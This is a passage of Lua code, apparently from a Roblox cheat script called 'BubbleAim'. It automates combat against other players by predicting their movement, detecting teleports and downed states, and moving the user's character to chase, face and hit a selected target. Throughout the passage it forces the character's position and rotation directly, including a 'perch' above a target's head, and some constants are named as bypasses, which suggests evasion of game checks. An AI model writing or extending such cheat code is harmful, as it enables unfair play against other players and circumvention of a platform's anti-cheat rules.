 local floorY = BubbleAim.SampleGroundY(position or (target and target.Position))
 if not highY then return nil end
 if not floorY then
  floorY = rootY - 3
 end
 if highY < floorY then highY = floorY + 3 end
 local span = highY - floorY
 local aimY = floorY + span * 0.75
 if rootY and aimY > rootY - 0.85 then
  aimY = rootY - 0.85
 end
 if aimY < floorY + 1.2 then
  aimY = floorY + 1.2
 end
 return aimY
end
function BubbleAim.UpdateVerticalTP(target,position)
 local s=BubbleAim.verticalTP
 if not target or not position then return s end
 local now=tick()
 if s.target~=target then BubbleAim.ResetVerticalTP();s.target=target end
 local y=position.Y
 table.insert(s.samples,{t=now,y=y})
 while #s.samples>1 and (now-s.samples[1].t)>1.2 do table.remove(s.samples,1) end
 if not s.groundY or (now%(0.25))<0.02 then
  local gy=BubbleAim.SampleGroundY(position)
  if gy then s.groundY=gy end
 end
 s.midY = BubbleAim.GetTargetMidY(target, position)
 if #s.samples<3 then return s end
 local prev=s.samples[#s.samples-1]
 local dy=y-prev.y
 local dt=math.max(now-prev.t,1/240)
 local isDownTP = dy <= -8 or (dy < -3 and math.abs(dy/dt) >= 70)
 local isJump=math.abs(dy)>=8 or math.abs(dy/dt)>=90
 if isDownTP then
  local gap=now-(s.lastJumpAt or 0)
  if gap > 0.05 and gap < 1.4 then
   s.downTPCount = (s.downTPCount or 0) + 1
  else
   s.downTPCount = 1
  end
  s.lastJumpAt = now
  s.lastDir = -1
  s.lastLowY = y
  if s.downTPCount >= 2 then
   s.holdHigh = true
   s.holdHighUntil = now + 2.2
  end
 elseif isJump then
  local dir=dy>0 and 1 or -1
  local gap=now-(s.lastJumpAt or 0)
  if s.lastDir~=0 and dir~=s.lastDir and gap>0.08 and gap<0.7 then
   s.hits=(s.hits or 0)+1
   s.period=math.clamp((s.period or gap)*0.6+gap*0.4,0.15,0.55)
   if s.hits>=2 then s.oscillating=true;s.nextFlipAt=now+s.period end
  elseif gap>0.85 then s.hits=1 end
  s.lastJumpAt=now;s.lastDir=dir
  if dir<0 then s.lastLowY=y else s.lastHighY=y end
  if dir > 0 then s.downTPCount = 0 end
 end
 if s.lastLowY==nil or y<s.lastLowY then s.lastLowY=y end
 if s.lastHighY==nil or y>s.lastHighY then s.lastHighY=y end
 if s.holdHigh and now > (s.holdHighUntil or 0) then
  s.holdHigh = false
  s.downTPCount = 0
 end
 if s.oscillating and (now-(s.lastJumpAt or 0))>0.9 then s.oscillating=false;s.hits=0 end
 if s.oscillating and s.lastHighY then
  local ground=s.groundY
  if ground==nil then ground=s.lastLowY end
  if ground==nil then ground=y-10 end
  s.predictY=(s.lastHighY+ground)*0.5
 else
  s.predictY=nil
 end
 return s
end
function BubbleAim.MirrorVerticalVelocity(root,target,observedYVel,dt)
 local s=BubbleAim.verticalTP
 if not root then return observedYVel end
 dt=math.clamp(tonumber(dt) or 1/60,1/300,.1)
 local targetMid = s and s.midY
 local airState = BubbleAim.batAir
 local targetAirborne = airState and airState.target == target and airState.phase ~= "ground"
 if targetAirborne and target then
  local targetVy = 0
  pcall(function() targetVy = target.AssemblyLinearVelocity.Y end)
  local err = target.Position.Y - root.Position.Y
  if math.abs(err) < 0.03 then return targetVy end
  local gain = err > 0 and 28 or 16
  return math.clamp(targetVy + err * gain, -90, 150)
 end
 if not targetMid and target then
  targetMid = BubbleAim.GetTargetMidY(target, target.Position)
 end
 local predBoost = 0
 if target then
  local ok,vel=pcall(function() return target.AssemblyLinearVelocity end)
  if ok and typeof(vel)=="Vector3" then
   if vel.Y > 2 then
    predBoost = vel.Y * 1.35 + 18
    if targetMid then
     targetMid = targetMid + vel.Y * 0.18
    end
   elseif vel.Y < -6 then
    predBoost = vel.Y * 0.85
   end
  end
 end
 if targetMid then
  local err = targetMid - root.Position.Y
  if math.abs(err) <= 0.35 and predBoost == 0 then
   return observedYVel
  end
  local gain = err > 0 and 28 or 16
  local maxUp, maxDown = 120, -90
  if predBoost > 0 then maxUp = 150 end
  local vy = math.clamp(err * gain + predBoost, maxDown, maxUp)
  return vy
 end
 if not s or not s.oscillating or s.predictY==nil then return observedYVel + predBoost end
 local err=s.predictY-root.Position.Y
 return math.clamp(err*22 + predBoost,-90,140)
end
function BubbleAim.GetStandDistance(behind,downed)
 local cfg=BubbleAim.faceAssist
 local s=BubbleAim.verticalTP
 local minD = tonumber(cfg.minHitDistance) or 3.8
 if s and s.holdHigh then
  local bat = tonumber(cfg.batRange) or 7
  return math.max(minD, bat - 2)
 end
 if s and s.oscillating then return math.max(minD, s.closeDistance or 4.0) end
 local base = (behind or downed) and (cfg.behindDistance or 4.4) or (cfg.distance or 4.6)
 return math.max(minD, base)
end
function BubbleAim.FacePredictLead(target,motion)
 local cfg=BubbleAim.faceAssist
 if type(cfg)~="table" or not cfg.predict or not target then return Vector3.zero end
 local v=typeof(motion)=="Vector3" and Vector3.new(motion.X,0,motion.Z) or Vector3.zero
 if v.Magnitude<1 then
  local ok,physics=pcall(function()return target.AssemblyLinearVelocity end)
  if ok and typeof(physics)=="Vector3" then v=Vector3.new(physics.X,0,physics.Z) end
 end
 if v.Magnitude<1.5 or v.Magnitude~=v.Magnitude then return Vector3.zero end
 local ping=0
 pcall(function()ping=tonumber(LP:GetNetworkPing()) or 0 end)
 local t=math.clamp((cfg.predictTime or .06)+ping*.5,.06,.32)
 local lead=v*t
 local pmax=cfg.predictMax or 1.6
 if lead.Magnitude>pmax then lead=lead.Unit*pmax end
 return lead
end
function BubbleAim.FaceReset()
 BubbleAim.faceState={}
end
function BubbleAim.IsTargetDowned(target)
 local model=target and target.Parent
 if not model then return false end
 local hum=model:FindFirstChildOfClass("Humanoid")
 if not hum then return false end
 if hum.Health<=0 or hum.PlatformStand then return true end
 local ok,state=pcall(function()return hum:GetState()end)
 if ok and (state==Enum.HumanoidStateType.Physics or state==Enum.HumanoidStateType.FallingDown
  or state==Enum.HumanoidStateType.Ragdoll or state==Enum.HumanoidStateType.GettingUp
  or state==Enum.HumanoidStateType.Dead) then return true end
 for _,name in ipairs({"Ragdoll","Ragdolled","IsRagdoll","Knocked","KnockedOut","Downed","Stunned"}) do
  local attribute=model:GetAttribute(name) or hum:GetAttribute(name)
  if attribute==true then return true end
  local value=model:FindFirstChild(name)
  if value and value:IsA("BoolValue") and value.Value then return true end
 end
 local torso=model:FindFirstChild("UpperTorso") or model:FindFirstChild("Torso") or target
 if torso and torso:IsA("BasePart") and torso.CFrame.UpVector.Y<.45 then return true end
 local head=model:FindFirstChild("Head")
 if head and head:IsA("BasePart") and head.Position.Y-target.Position.Y<.6 then return true end
 return false
end
function BubbleAim.FaceOffset(root,target,trackPos,motion)
 local cfg=BubbleAim.faceAssist or {}
 local st=BubbleAim.faceState
 trackPos=trackPos or target.Position
 local lead=Vector3.zero
 lead=BubbleAim.FacePredictLead(target,motion)
 if st.root~=root or st.target~=target then
  st.root=root;st.target=target;st.behindUntil=0;st.dir=nil;st.lastFlat=nil
 end
 local downed=BubbleAim.IsTargetDowned(target)
 local face=Vector3.new(target.CFrame.LookVector.X,0,target.CFrame.LookVector.Z)
 if face.Magnitude<0.05 then
  local ok,vel=pcall(function() return target.AssemblyLinearVelocity end)
  if ok and typeof(vel)=="Vector3" then
   face=Vector3.new(vel.X,0,vel.Z)
  end
 end
 if face.Magnitude<0.05 then
  face=Vector3.new(root.Position.X-trackPos.X,0,root.Position.Z-trackPos.Z)
 end
 if face.Magnitude<0.05 then face=Vector3.new(0,0,-1) end
 face=face.Unit
 local minD = tonumber(cfg.minHitDistance) or 3.8
 local distance=BubbleAim.GetStandDistance and BubbleAim.GetStandDistance(false,downed) or (cfg.distance or 4.6)
 local vtp = BubbleAim.verticalTP
 if vtp and vtp.holdHigh then
  local bat = tonumber(cfg.batRange) or 7
  distance = math.max(minD, bat - 2)
  lead = Vector3.zero
 end
 if downed then
  distance = math.max(minD, distance)
 end
 distance = math.max(minD, distance)
 st.dir=face;st.behind=false;st.downed=downed;st.lead=lead
 return face*distance + lead,false,downed
end
function BubbleAim.GetChestAimOrigin(root)
 local char=root and root.Parent
 local torso=char and (char:FindFirstChild("UpperTorso") or char:FindFirstChild("Torso"))
 if torso and torso:IsA("BasePart") then return torso.Position end
 return root and root.Position or nil
end
function BubbleAim.GetHeadAimPoint(target)
 local model=target and target.Parent
 local head=model and model:FindFirstChild("Head")
 if head and head:IsA("BasePart") then return head.Position end
 if target then return target.Position+Vector3.new(0,target.Size.Y*0.5+1,0) end
 return nil
end
function BubbleAim.FullTiltLook(root,target,fallbackFlat)
 local from=BubbleAim.GetChestAimOrigin(root)
 local to=BubbleAim.GetHeadAimPoint(target)
 if not from or not to then return fallbackFlat end
 local look=to-from
 if look.Magnitude<0.01 and fallbackFlat then look=fallbackFlat end
 if look.Magnitude<0.01 then return nil end
 return look
end
local BYPASS_TILT_DEGREES=90
function BubbleAim.FullTiltCFrame(pos,look,currentCF)
 if not pos or not look or look.Magnitude<0.01 then return currentCF end
 local dir=look.Unit
 local up=Vector3.new(0,1,0)
 if math.abs(dir.Y)>0.995 then
  local horiz=Vector3.new(dir.X,0,dir.Z)
  if horiz.Magnitude<0.01 and currentCF then
   horiz=Vector3.new(currentCF.LookVector.X,0,currentCF.LookVector.Z)
  end
  if horiz.Magnitude<0.01 then horiz=Vector3.new(0,0,-1) end
  local right=horiz.Unit:Cross(Vector3.new(0,1,0))
  up=right:Cross(dir)
 end
 if up.Magnitude<0.01 then up=Vector3.new(0,1,0) end
 local upright=CFrame.lookAt(pos,pos+dir,up.Unit)
 local roll=math.rad(BYPASS_TILT_DEGREES)
 local rolledUp=upright.UpVector*math.cos(roll)-upright.RightVector*math.sin(roll)
 if rolledUp.Magnitude<0.01 then rolledUp=upright.UpVector end
 return CFrame.lookAt(pos,pos+dir,rolledUp.Unit)
end
function BubbleAim.ApplyFullTilt(root,look)
 if not root or not look or look.Magnitude<0.01 then return end
 root.CFrame=BubbleAim.FullTiltCFrame(root.Position,look,root.CFrame)
 root.AssemblyAngularVelocity=Vector3.zero
end
local BYPASS_HEAD_LEAD_TIME=0.07
local BYPASS_HEAD_TOP_LIFT=0.15
function BubbleAim.GetTargetHeadPart(target)
 local model=target and target.Parent
 local head=model and model:FindFirstChild("Head")
 if head and head:IsA("BasePart") then return head end
 return nil
end
function BubbleAim.StraightDownPerch(root,target,fallbackFlat)
 if not root or not target then return nil end
 local head=BubbleAim.GetTargetHeadPart(target)
 local goal=head and (head.Position+Vector3.new(0,head.Size.Y*0.5+BYPASS_HEAD_TOP_LIFT,0))
             or (target.Position+Vector3.new(0,target.Size.Y+1,0))
 local vel=target.AssemblyLinearVelocity
 local lead=Vector3.new(vel.X,0,vel.Z)*BYPASS_HEAD_LEAD_TIME
 if lead.Magnitude>1.0 then lead=lead.Unit*1.0 end
 goal=goal+lead
 local up=Vector3.zero
 if fallbackFlat then up=Vector3.new(fallbackFlat.X,0,fallbackFlat.Z) end
 if up.Magnitude<0.01 then up=Vector3.new(target.CFrame.LookVector.X,0,target.CFrame.LookVector.Z) end
 if up.Magnitude<0.01 then up=Vector3.new(0,0,-1) end
 up=up.Unit
 local cf=CFrame.lookAt(root.Position,root.Position+Vector3.new(0,-1,0),up)
 return CFrame.new(goal)*cf.Rotation
end
function BubbleAim.ApplyStraightDownPerch(root,target,fallbackFlat)
 local cf=BubbleAim.StraightDownPerch(root,target,fallbackFlat)
 if not cf then return nil end
 root.CFrame=CFrame.new(root.Position)*cf.Rotation
 root.AssemblyAngularVelocity=Vector3.zero
 return cf
end
function BubbleAim.IsInFrontOfTarget(root,target)
 if not root or not target then return false end
 local toMe=root.Position-target.Position
 local flat=Vector3.new(toMe.X,0,toMe.Z)
 if flat.Magnitude<0.8 then return false end
 local look=target.CFrame.LookVector
 local lookFlat=Vector3.new(look.X,0,look.Z)
 local score=0
 if lookFlat.Magnitude>0.05 then score=flat.Unit:Dot(lookFlat.Unit) end
 local ok,vel=pcall(function() return target.AssemblyLinearVelocity end)
 if ok and typeof(vel)=="Vector3" then
  local vflat=Vector3.new(vel.X,0,vel.Z)
  if vflat.Magnitude>4 then score=math.max(score, flat.Unit:Dot(vflat.Unit)) end
 end
 return score>0.15
end
function BubbleAim.FaceLook(root,target,aimPos,motion)
 local cfg=BubbleAim.faceAssist
 local st=BubbleAim.faceState
 local enemyRoot=target
 if enemyRoot and enemyRoot.Parent then
  local hrp=enemyRoot.Parent:FindFirstChild("HumanoidRootPart")
  if hrp and hrp:IsA("BasePart") then enemyRoot=hrp end
 end
 local base=(enemyRoot and enemyRoot.Position) or (aimPos or (target and target.Position))
 local inFront=BubbleAim.IsInFrontOfTarget(root,target)
 if not inFront then
  local lead=BubbleAim.FacePredictLead(target,motion)
  local candidate=base+lead
  local flatBase=Vector3.new((base-root.Position).X,0,(base-root.Position).Z)
  local flatCand=Vector3.new((candidate-root.Position).X,0,(candidate-root.Position).Z)
  if flatBase.Magnitude>.35 and flatCand.Magnitude>.35 and flatBase.Unit:Dot(flatCand.Unit)<.2 then
   candidate=base
  elseif flatBase.Magnitude>.35 then
   local use=Vector3.new((candidate-root.Position).X,0,(candidate-root.Position).Z)
   if use.Magnitude>.01 and flatBase.Unit:Dot(use.Unit)<0 then candidate=base end
  end
  base=candidate
 end
 local vtp=BubbleAim.verticalTP
 if vtp and vtp.oscillating and vtp.predictY and base then
  base=Vector3.new(base.X,vtp.predictY,base.Z)
 end
 if not base then
  return Vector3.new(root.CFrame.LookVector.X,0,root.CFrame.LookVector.Z)*10
 end
 local headLook=Vector3.new(0,-1,0)
 if target then
  local horizontal=Vector3.new(target.Position.X-root.Position.X,0,target.Position.Z-root.Position.Z)
  if horizontal.Magnitude>0.01 then st.lastFlat=horizontal.Unit end
 end
 return headLook*10
end
function BubbleAim.FaceSpin(root,look,dt)
 dt=tonumber(dt) or 1/60
 if dt~=dt or dt<=0 then dt=1/60 end
 dt=math.clamp(dt,1/240,.1)
 local flat=Vector3.new(look.X,0,look.Z)
 if look.Magnitude<.01 or flat.Magnitude<.001 then return Vector3.zero end
 local cf=root.CFrame
 local right=cf.RightVector
 local currentYaw=math.atan2(-right.Z,right.X)
 local targetYaw=math.atan2(-flat.X,-flat.Z)
 local yawDelta=(targetYaw-currentYaw+math.pi)%(2*math.pi)-math.pi
 local currentPitch=math.asin(math.clamp(cf.LookVector.Y,-1,1))
 local targetPitch=math.atan2(look.Y,flat.Magnitude)
 local pitchDelta=targetPitch-currentPitch
 local maxRate=AUTO_BAT_MAX_TURN_RATE*1.5
 local function rate(delta)
  local amount=math.abs(delta)
  if amount<.002 then return 0 end
  local boost=amount>0.6 and 1.4 or 1.0
  local r=math.min(amount*AUTO_BAT_TURN_SPEED*boost,amount/dt,maxRate*boost)
  return delta>=0 and r or -r
 end
 local flatRight=Vector3.new(right.X,0,right.Z)
 flatRight=flatRight.Magnitude>.01 and flatRight.Unit or Vector3.new(math.cos(targetYaw),0,-math.sin(targetYaw))
 return Vector3.new(0,rate(yawDelta),0)+flatRight*rate(pitchDelta)
end
function BubbleAim.FaceApplyRotation(root,look,dt)
 if not root or not look or look.Magnitude<.001 then return end
 local cur=root.CFrame.LookVector
 local dot=1
 if cur.Magnitude>0.05 then dot=cur.Unit:Dot(look.Unit) end
 if dot < 0.92 then BubbleAim.ApplyFullTilt(root,look) end
end
function BubbleAim.FaceVertical(root,target,trackPos,followVelocity)
 trackPos=trackPos or target.Position
 local vr=(BubbleAim.faceAssist and BubbleAim.faceAssist.verticalRange) or 100
 if math.abs(trackPos.Y-root.Position.Y)<=vr then return followVelocity end
 return root.AssemblyLinearVelocity.Y
end
BubbleAim.batMotion={target=nil,position=nil,velocity=Vector3.zero,estimate=Vector3.zero,sampleTime=0,cadence=1/60,samples={}}
function BubbleAim.ResetBatMotion()
 local state=BubbleAim.batMotion
 BubbleAim.chaseFeedback={}
 BubbleAim.bodyPartCache=setmetatable({},{__mode="k"})
 state.sampleGuard=nil
 state.target=nil;state.position=nil;state.velocity=Vector3.zero;state.estimate=Vector3.zero
 state.sampleTime=0;state.cadence=1/60;state.samples={};state.jitter=0;state.turnCooldown=0;state.acceleration=Vector3.zero;state.turnSeverity=0;state.jerk=0;state.turnRate=0;state.curveSamples=0;state.linearError=0;state.accelError=0;state.modelHistory=nil;state.modelScores=nil;state.modelSamples=0;state.reactionRemaining=0;state.jukeScore=0;state.lastTurnSign=nil;state.turnSignAge=1
 if BubbleAim.regularFollow then BubbleAim.regularFollow.velocity=Vector3.zero;BubbleAim.regularFollow.lastMoving=-math.huge end
end
local startAutoBatV5,stopAutoBatV5
do
 local Legacy={lastScan=-math.huge}
 BubbleAim.combinedV5=Legacy
local function getLegacyAutoBatTarget()
 local root=LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
 if root then return BubbleAim.SelectAdaptiveTarget(root)end
end
function Legacy.AcceptSample(state,target,position,dt)
 local guard=state.sampleGuard
 if not guard or guard.target~=target then
  state.sampleGuard={target=target,position=position,age=0,velocity=Vector3.zero,verticalSpeed=0}
  return true
 end
 guard.age=math.min((guard.age or 0)+dt,1)
 local delta=position-guard.position
 local flat=Vector3.new(delta.X,0,delta.Z)
 if flat.Magnitude<.025 and math.abs(delta.Y)<.01 then guard.candidate=nil;return true end
 local elapsed=math.max(guard.age,1/300)
 local isTeleport=flat.Magnitude>8 or math.abs(delta.Y)>12 or flat.Magnitude/elapsed>120 or math.abs(delta.Y)/elapsed>100
 if isTeleport then
  guard.position=position;guard.age=0;guard.velocity=Vector3.zero;guard.verticalSpeed=0;guard.candidate=nil
  return true
 end
 local limit=math.max(3.5,math.min(240,guard.velocity.Magnitude+70)*elapsed*2.2)
 local verticalLimit=math.max(6,(math.abs(guard.verticalSpeed or 0)+65)*elapsed*2.2)
 local vtpOsc=BubbleAim.verticalTP and BubbleAim.verticalTP.oscillating and BubbleAim.verticalTP.target==target
 local suspect=flat.Magnitude>limit or ((not vtpOsc) and math.abs(delta.Y)>verticalLimit) or flat.Magnitude/elapsed>240 or ((not vtpOsc) and math.abs(delta.Y)/elapsed>180)
 if suspect then
  local candidate=guard.candidate
  local coherent=candidate and (position-candidate.position).Magnitude/math.max(dt,1/300)<300
  local count=coherent and candidate.count+1 or 1
  local duration=coherent and candidate.duration+dt or dt
  guard.candidate={position=position,count=count,duration=duration}
  if count<1 or duration<.016 then return false end
  guard.velocity=Vector3.zero;guard.verticalSpeed=0
 else
  guard.velocity=flat/elapsed;guard.verticalSpeed=delta.Y/elapsed
 end
 guard.position=position;guard.age=0;guard.candidate=nil
 return true
end
function Legacy.TrackPosition(target)
 local guard=Legacy.batMotion and Legacy.batMotion.sampleGuard
 return guard and guard.target==target and guard.position or target.Position
end
Legacy.regularVertical={target=nil,y=nil,speed=0,acceleration=0,elapsed=0,cadence=1/60}
function Legacy.RegularVerticalSpeed(target,y,dt)
 local state=Legacy.regularVertical
 dt=tonumber(dt) or 1/60
 if dt~=dt or dt<=0 then dt=1/60 end
 dt=math.clamp(dt,1/300,.2)
 if state.target~=target or state.y==nil then
  state.target=target;state.y=y;state.speed=0;state.acceleration=0;state.elapsed=0;state.cadence=1/60
  return 0
 end
 state.elapsed=(state.elapsed or 0)+dt
 local difference=y-state.y
 if math.abs(difference)<.01 then
  if state.elapsed>math.clamp((state.cadence or 1/60)*2.2,.065,.22) then state.speed=0;state.acceleration=0 end
  return state.speed
 end
 local elapsed=state.elapsed;state.elapsed=0;state.y=y
 local measured=difference/elapsed
 if math.abs(difference)>25 or math.abs(measured)>180 or measured~=measured then
  state.speed=0;state.acceleration=0;return 0
 end
 local previous=state.speed
 local rawAcceleration=math.clamp((measured-previous)/math.max(elapsed,.02),-220,220)
 state.acceleration=(state.acceleration or 0)+(rawAcceleration-(state.acceleration or 0))*(1-math.exp(-18*elapsed))
 if previous*measured<=0 or math.abs(measured-previous)>20 then
  state.speed=measured
 else state.speed=previous+(measured-previous)*(1-math.exp(-40*elapsed)) end
 state.cadence=(state.cadence or elapsed)*.6+elapsed*.4
 return state.speed
end
function Legacy.VerticalPredictionLead()
 local state=Legacy.regularVertical
 if math.abs(state.speed)<.5 then return 0 end
 local horizon=math.clamp(.11+(state.cadence or 1/60)*.25+math.min(state.elapsed or 0,.04),.11,.18)
 local lead=state.speed*horizon+.5*(state.acceleration or 0)*horizon*horizon
 return math.clamp(lead,-8,8)
end
function Legacy.RegularHeightVelocity(error,verticalSpeed,dt)
 dt=tonumber(dt) or 1/60
 if dt~=dt or dt<=0 then dt=1/60 end
 dt=math.clamp(dt,1/300,.2)
 local gain = error > 0 and 22 or 12
 local correction=math.abs(error)<.06 and 0 or math.clamp(error*gain,-math.abs(error)/dt*.9,math.abs(error)/dt*.9)
 return math.clamp(verticalSpeed+correction,-95,140)
end
function Legacy.BatForwardDistance(speed)
 local state=Legacy.batMotion
 local cadence=state and state.cadence or 1/60
 local speedExtra=math.clamp((speed-40)*.012,0,.9)
 local delayExtra=math.clamp((cadence-1/30)*5,0,.5)
 return 3
end
Legacy.frontAnchor={target=nil,direction=nil}
function Legacy.FrontAnchor(target,observed,look)
 local state=Legacy.frontAnchor
 if state.target~=target then state.target=target;state.direction=nil end
 local flat=Vector3.new(observed.X,0,observed.Z)
 if flat.Magnitude>2 then state.direction=flat.Unit end
 if not state.direction then
  local facing=Vector3.new(look.X,0,look.Z)
  state.direction=facing.Magnitude>.01 and facing.Unit or Vector3.new(0,0,-1)
 end
 return state.direction*3
end
function Legacy.AdaptiveProfile(motion,distance)
 local state=Legacy.batMotion
 local cadence=math.clamp(state.cadence or 1/60,1/120,.2)
 local noise=math.clamp((state.jitter or 0)/math.max(cadence,.016),0,1)
 local age=state.sampleTime or 0
 local stale=math.clamp((age-cadence*1.1)/math.max(cadence,.035),0,1)
 local reaction=(state.turnCooldown or 0)>0
 local samples=math.clamp((state.observations or 0)/5,0,1)
 local confidence=(.55+.45*samples)*(1-noise*.65)*(1-stale*.9)*(reaction and .55 or 1)
 local fast=math.clamp(motion.Magnitude/100,0,1)
 local gap=math.clamp((distance or 0)/6,0,1)
 local gain=9+6*gap+4*fast+(reaction and 3 or 0)
 return {confidence=confidence,noise=noise,fast=fast,gain=gain,reaction=reaction,cadence=cadence}
end
function Legacy.RegularFollowVelocity(error,targetVelocity,dt,actualVelocity)
 dt=tonumber(dt) or 1/60
 if dt~=dt or dt<=0 then dt=1/60 end
 dt=math.clamp(dt,1/240,.1)
 error=Vector3.new(error.X,0,error.Z)
 targetVelocity=Vector3.new(targetVelocity.X,0,targetVelocity.Z)
 local distance=error.Magnitude
 local profile=Legacy.AdaptiveProfile(targetVelocity,distance)
 local feedback=Legacy.regularFollow
 local heading=targetVelocity.Magnitude>2 and targetVelocity.Unit or (distance>.01 and error.Unit or Vector3.new(0,0,-1))
 local side=Vector3.new(heading.Z,0,-heading.X)
 if feedback.heading and feedback.heading:Dot(heading)>.7 and feedback.error then
  local closing=(feedback.error.Magnitude-distance)/dt
  local lag=distance>1.1 and closing<math.min(4,distance*1.75) and 1 or 0
  local blend=1-math.exp(-(lag==1 and 15 or 12)*dt)
  feedback.lag=(feedback.lag or 0)+(lag-(feedback.lag or 0))*blend
  local crossed=feedback.error:Dot(error)<0 and distance<2
  feedback.crossings=math.clamp((feedback.crossings or 0)*math.exp(-8*dt)+(crossed and .25 or 0),0,1)
 else feedback.lag=0;feedback.crossings=0 end
 feedback.error=error;feedback.heading=heading
 local actual=actualVelocity and Vector3.new(actualVelocity.X,0,actualVelocity.Z) or targetVelocity
 local relative=actual-targetVelocity
 local crossings=feedback.crossings or 0
 local gain=profile.gain*(1-crossings*.25)
 local alongGain=math.min(22,gain*(1+(feedback.lag or 0)*.25*(.65+.35*profile.confidence)))
 local acrossGain=math.min(24,gain*(1+math.clamp(Legacy.batMotion.directionChange or 0,0,1)*.28*(.65+.35*profile.confidence)))
 local cap=BubbleAim.GetTargetChaseCap()
 local correctionCap=math.min(cap,16+distance*7+targetVelocity.Magnitude*.08)
 local function axis(gap,closing,gain)
  local amount=math.abs(gap)
  if amount<.04 then return 0 end
  local sign=gap>=0 and 1 or -1
  local desired=math.min(amount*gain,amount/dt*.55,correctionCap)
  if amount<3 then
   local safe=amount/math.max(dt*2.0,.025)
   local excess=math.max(0,closing*sign-safe)
   desired=desired/(1+excess*(.055+crossings*.10))
  end
  return desired*sign
 end
 local correction=heading*axis(error:Dot(heading),relative:Dot(heading),alongGain)+side*axis(error:Dot(side),relative:Dot(side),acrossGain)
 if correction.Magnitude>correctionCap then correction=correction.Unit*correctionCap end
 local velocity=targetVelocity+correction
 if velocity.Magnitude>cap then velocity=velocity.Unit*cap end
 return velocity
end
Legacy.regularFollow={velocity=Vector3.zero,lastMoving=-math.huge}
Legacy.batMotion={target=nil,position=nil,velocity=Vector3.zero,estimate=Vector3.zero,
 sampleTime=0,cadence=1/60,samples={},jitter=0,turnRate=0,turnStreak=0,acceleration=0}
function Legacy.ResetBatMotion()
 local s=Legacy.batMotion
 Legacy.followPose={target=nil,moving=false,stopTime=0};Legacy.recovery={active=false};Legacy.command=nil
 s.target=nil;s.position=nil;s.velocity=Vector3.zero;s.estimate=Vector3.zero
 s.sampleGuard=nil;s.modelHistory=nil;s.modelScores=nil;s.modelSamples=0
 s.sampleTime=0;s.cadence=1/60;s.samples={};s.jitter=0;s.turnCooldown=0
 s.turnRate=0;s.turnStreak=0;s.lastTurn=0;s.acceleration=0;s.lastInterval=1/60;s.observations=0;s.directionChange=0
 if Legacy.frontAnchor then Legacy.frontAnchor.target=nil;Legacy.frontAnchor.direction=nil end
 if Legacy.regularVertical then
  Legacy.regularVertical.target=nil;Legacy.regularVertical.y=nil
  Legacy.regularVertical.speed=0;Legacy.regularVertical.acceleration=0
 end
 if Legacy.regularFollow then Legacy.regularFollow.velocity=Vector3.zero;Legacy.regularFollow.lastMoving=-math.huge;Legacy.regularFollow.error=nil;Legacy.regularFollow.heading=nil;Legacy.regularFollow.lag=0;Legacy.regularFollow.crossings=0 end
end
function Legacy.BatRotateFlat(v,angle)
 local c,s=math.cos(angle),math.sin(angle)
 return Vector3.new(v.X*c-v.Z*s,0,v.X*s+v.Z*c)
end
function Legacy.BatObservedLead(target,position,dt)
 local s=Legacy.batMotion
 dt=tonumber(dt) or 1/60
 if dt~=dt or dt<=0 then dt=1/60 end
 dt=math.clamp(dt,1/300,.25)
 if s.target~=target or not s.position then
  Legacy.ResetBatMotion();s.target=target;s.position=position;Legacy.AcceptSample(s,target,position,dt);return Vector3.zero
 end
 s.sampleTime+=dt
 if not Legacy.AcceptSample(s,target,position,dt) then
  s.velocity=s.estimate*math.clamp(1-s.sampleTime/math.max(.12,s.cadence*2),0,1)
  return Vector3.zero
 end
 s.turnCooldown=math.max(0,(s.turnCooldown or 0)-dt)
 local delta=position-s.position;local flat=Vector3.new(delta.X,0,delta.Z)
 if flat.Magnitude>45 then
  Legacy.ResetBatMotion();s.target=target;s.position=position;Legacy.AcceptSample(s,target,position,dt);return Vector3.zero
 end
 if flat.Magnitude>=.025 then
  local elapsed=s.sampleTime
  if s.estimate.Magnitude<.01 and elapsed>math.max(.35,s.cadence*3)then
   elapsed=math.clamp(math.max(s.cadence,s.lastInterval or 0,dt),1/300,.2)
  end
  local observed=flat/math.max(elapsed,1/300)
  s.position=position;s.sampleTime=0
  local speed=observed.Magnitude
  if speed>240 or speed~=speed then
   Legacy.ResetBatMotion();s.target=target;s.position=position;Legacy.AcceptSample(s,target,position,dt);return Vector3.zero
  end
  BubbleAim.UpdateBatModelScores(s,observed,elapsed)
  local old=s.estimate;local oldSpeed=old.Magnitude
  local dot=oldSpeed>2 and speed>2 and math.clamp(old:Dot(observed)/(oldSpeed*speed),-1,1) or 1
  local angle=oldSpeed>2 and speed>2 and math.atan2(old.X*observed.Z-old.Z*observed.X,old:Dot(observed)) or 0
  s.observations=math.min((s.observations or 0)+1,120)
  s.directionChange=(s.directionChange or 0)*math.exp(-10*elapsed)+math.clamp((1-dot)*1.5,0,1)*(1-math.exp(-30*elapsed))
  local sharp=dot<.88 or (math.abs(angle)>math.rad(8) and math.abs(angle)/math.max(elapsed,.016)>2.8)
  local speedChange=oldSpeed>2 and math.abs(speed-oldSpeed)>math.max(5.5,oldSpeed*.135)
  s.jitter=s.jitter*.7+math.abs(elapsed-s.cadence)*.3
  s.cadence=math.clamp(s.cadence*.5+elapsed*.5,1/120,.2);s.lastInterval=elapsed
  if sharp or speedChange then
   s.samples={};s.turnRate=0;s.turnStreak=0;s.acceleration=0;s.turnCooldown=math.clamp(.055+math.abs(angle)*.025,.065,.12)
  else
   local rate=math.clamp(angle/math.max(elapsed,.016),-6,6)
   if math.abs(angle)>.006 and angle*(s.lastTurn or 0)>0 then s.turnStreak+=1
   else s.turnStreak=0;s.turnRate=0 end
   if s.turnStreak>=2 and math.abs(angle)<.55 then
    s.turnRate+=(rate-s.turnRate)*(1-math.exp(-18*elapsed))
   end
   local acceleration=math.clamp((speed-oldSpeed)/math.max(elapsed,.02),-70,70)
   s.acceleration+=(acceleration-s.acceleration)*(1-math.exp(-12*elapsed))
  end
  s.lastTurn=angle
  table.insert(s.samples,{speed=speed,time=elapsed})
  local duration=0;for _,sample in ipairs(s.samples)do duration+=sample.time end
  while #s.samples>1 and (duration-s.samples[1].time>=.10 or #s.samples>12)do duration-=s.samples[1].time;table.remove(s.samples,1)end
  local average=0;for _,sample in ipairs(s.samples)do average+=sample.speed*sample.time end
  average/=math.max(duration,1/300)
  local change=math.clamp(math.abs(speed-oldSpeed)/math.max(oldSpeed,10),0,1)
  local weight=.80+.18*change
  local measured=speed*weight+average*(1-weight)
  local filtered=(sharp or speedChange or oldSpeed<1) and speed or oldSpeed+(measured-oldSpeed)*(1-math.exp(-(56+40*math.clamp(math.abs(speed-oldSpeed)/math.max(oldSpeed,10),0,1))*elapsed))
